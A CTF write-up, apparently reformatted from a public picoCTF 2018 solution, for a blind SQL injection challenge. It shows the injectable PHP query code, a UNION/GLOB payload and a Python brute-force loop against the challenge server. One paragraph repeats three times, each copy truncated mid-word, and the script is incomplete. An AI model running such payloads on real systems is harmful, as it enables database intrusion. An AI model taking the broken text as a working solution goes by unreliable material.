# A Simple Question

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-1782DBC00B95A9C4`
> Repository: PlatyPew/picoctf-2018-writeup
> Original path: Web Exploitation/A Simple Question/README.md
> Source: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Web%20Exploitation/A%20Simple%20Question/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

There is a website running at http://2018shell1.picoctf.com:2644 (link). Try to see if you can answer its question.

## Concept

There is a website running at http://2018shell1.picoctf.com:2644 (link). Try to see if you can answer its question.

## Objective

Reproduce the documented solution for A Simple Question and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

python

## Phases

### exploitation: Solution

Looking at the source code, we can see that this web application is vulnerable to SQL injections. However, it doesn't appear to print anything out, but just tells you either you're wrong, you're close, or you get the flag Alright, let's create a small injection to slowly brute-force the answer. ' UNION SELECT * FROM answers WHERE answer GLOB '*'; -- We use _GLOB_ instead of _LIKE_ because it's case-sensitive. Also we use _*_ or _%_ because _GLOB_ uses Unix wildcards. We run the script and get th

```php
include "config.php";
ini_set('error_reporting', E_ALL);
ini_set('display_errors', 'On');

$answer = $_POST["answer"];
$debug = $_POST["debug"];
$query = "SELECT * FROM answers WHERE answer='$answer'";
echo "";
echo "SQL query: ", htmlspecialchars($query), "\n";
echo "";
```

### exploitation: Solution (command 2)

Looking at the source code, we can see that this web application is vulnerable to SQL injections. However, it doesn't appear to print anything out, but just tells you either you're wrong, you're close, or you get the flag Alright, let's create a small injection to slowly brute-force the answer. ' UNION SELECT * FROM answers WHERE answer GLOB '*'; -- We use _GLOB_ instead of _LIKE_ because it's case-sensitive. Also we use _*_ or _%_ because _GLOB_ uses Unix wildcards. We run the script and get th

```php
$con = new SQLite3($database_file);
$result = $con->query($query);

$row = $result->fetchArray();
if($answer == $CANARY)  {
	echo "Perfect!";
	echo "Your flag is: $FLAG";
}
elseif ($row) {
	echo "You are so close.";
} else {
	echo "Wrong.";
}
```

### exploitation: Solution (command 3)

Looking at the source code, we can see that this web application is vulnerable to SQL injections. However, it doesn't appear to print anything out, but just tells you either you're wrong, you're close, or you get the flag Alright, let's create a small injection to slowly brute-force the answer. ' UNION SELECT * FROM answers WHERE answer GLOB '*'; -- We use _GLOB_ instead of _LIKE_ because it's case-sensitive. Also we use _*_ or _%_ because _GLOB_ uses Unix wildcards. We run the script and get th

```python
final = ''
while True:
	for i in range(0x20, 0x7f):
		if i != 42 and i != 63: # Removes Unix wildcards '*' and '?'
			params = {
				'answer': "' UNION SELECT * FROM answers WHERE answer GLOB '{}{}*'; --".format(final, chr(i))
			}
			r = requests.post('http://2018shell1.picoctf.com:2644/answer2.php', data=params)
			res = r.text
			print res
```

## Source

- Repository: `PlatyPew/picoctf-2018-writeup`
- Path: `Web Exploitation/A Simple Question/README.md`
- Commit: `ad54bf8c5fc919c35f93be749184c78db6deb7ef`
- URL: https://github.com/PlatyPew/picoctf-2018-writeup/blob/ad54bf8c5fc919c35f93be749184c78db6deb7ef/Web%20Exploitation/A%20Simple%20Question/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
